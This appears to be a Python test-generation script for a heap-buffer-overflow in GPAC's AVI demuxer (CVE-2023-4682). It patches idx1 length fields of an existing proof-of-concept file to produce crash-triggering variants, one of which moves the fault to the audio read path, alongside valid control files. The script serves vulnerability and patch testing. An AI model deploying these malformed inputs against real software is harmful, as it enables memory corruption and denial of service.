#!/usr/bin/env python3
"""Generate AVI probe cases for gpac.cve-2023-4682 from the PoC crash1 and two
valid control AVIs.

The invariant under test: in the AVI demux loop the packet buffer is sized by
AVI_frame_size(cur_frame)/AVI_audio_size(aud_frame) while AVI_read_frame /
AVI_read_audio read AVI->video_index[video_pos].len / audio_index[...].len
bytes; the read index must stay equal to the buffer index. The base fails to
advance the read index when a buffered read returns short, so a frame whose
declared len runs past EOF makes the following frame read a mismatched length
into the wrong-sized buffer (CWE-122 heap-buffer-overflow). The developer patch
advances the index before the read, so a short read no longer desyncs.

Cases edit only idx1 len fields of crash1 (each entry is 16 bytes at
idx1_base, fields ckid[4] flags[4] off[4] len[4]); the valid controls are
built by MP4Box and copied unchanged.
Run each with: MP4Box -dash 1000 -out /dev/null <file>.
"""
import struct, sys, shutil
from pathlib import Path

CASES = Path(sys.argv[1])          # input dir holding crash1, ctrl_v.avi, ctrl_a.avi
OUT = Path(sys.argv[2])            # output dir
OUT.mkdir(parents=True, exist_ok=True)

poc = (CASES / "crash1").read_bytes()
idx1 = poc.find(b"idx1")
base = idx1 + 8                    # first entry

def entry_off(e):
    return base + e * 16

def fourcc(b, e):
    o = entry_off(e)
    return b[o:o+4]

def set_len(b, e, val):
    b = bytearray(b)
    o = entry_off(e) + 12
    struct.pack_into("<I", b, o, val & 0xFFFFFFFF)
    return bytes(b)

def get_len(b, e):
    o = entry_off(e) + 12
    return struct.unpack_from("<I", b, o)[0]

# identify the trigger (first 00dc video entry with an oversized len) and the
# first audio entry (01wb)
nent = struct.unpack_from("<I", poc, idx1+4)[0] // 16
trigger = None
first_audio = None
first_small_video = None
for e in range(nent):
    fc = fourcc(poc, e)
    ln = get_len(poc, e)
    if fc == b"00dc":
        if ln > 1_000_000 and trigger is None:
            trigger = e
        elif ln < 100_000 and first_small_video is None and (trigger is None):
            first_small_video = e
    if fc == b"01wb" and first_audio is None:
        first_audio = e
# a normal small video frame that occurs AFTER the trigger, to re-point the fault
alt_video = None
for e in range(nent):
    if fourcc(poc, e) == b"00dc" and get_len(poc, e) < 100_000 and e > (trigger or 0):
        alt_video = e
        break

print(f"entries={nent} trigger(video huge)={trigger} len={get_len(poc,trigger)} "
      f"first_audio={first_audio} alt_video={alt_video}")

BIG = 5_000_000   # a len that runs past EOF (file is ~72 KB) -> short read

def write(name, data):
    (OUT / name).write_bytes(data)
    print(f"wrote {name} {len(data)} bytes")

# 1. poc: unchanged
write("poc", poc)
# 2. v_fixlen: neutralise the one malicious video len -> no short read -> no desync
write("v_fixlen", set_len(poc, trigger, 100))
# 3. v_altframe: neutralise the trigger but oversize a later video frame -> fault
#    re-points to a sibling video frame (same branch, different index)
b = set_len(poc, trigger, 100)
b = set_len(b, alt_video, BIG)
write("v_altframe", b)
# 4. a_bigonly: neutralise the video trigger, oversize the first audio chunk ->
#    the audio read (AVI_read_audio) desyncs, isolating the sibling function
b = set_len(poc, trigger, 100)
b = set_len(b, first_audio, BIG)
write("a_bigonly", b)
# 5,6 valid controls
write("ctrl_v", (CASES / "ctrl_v.avi").read_bytes())
write("ctrl_a", (CASES / "ctrl_a.avi").read_bytes())
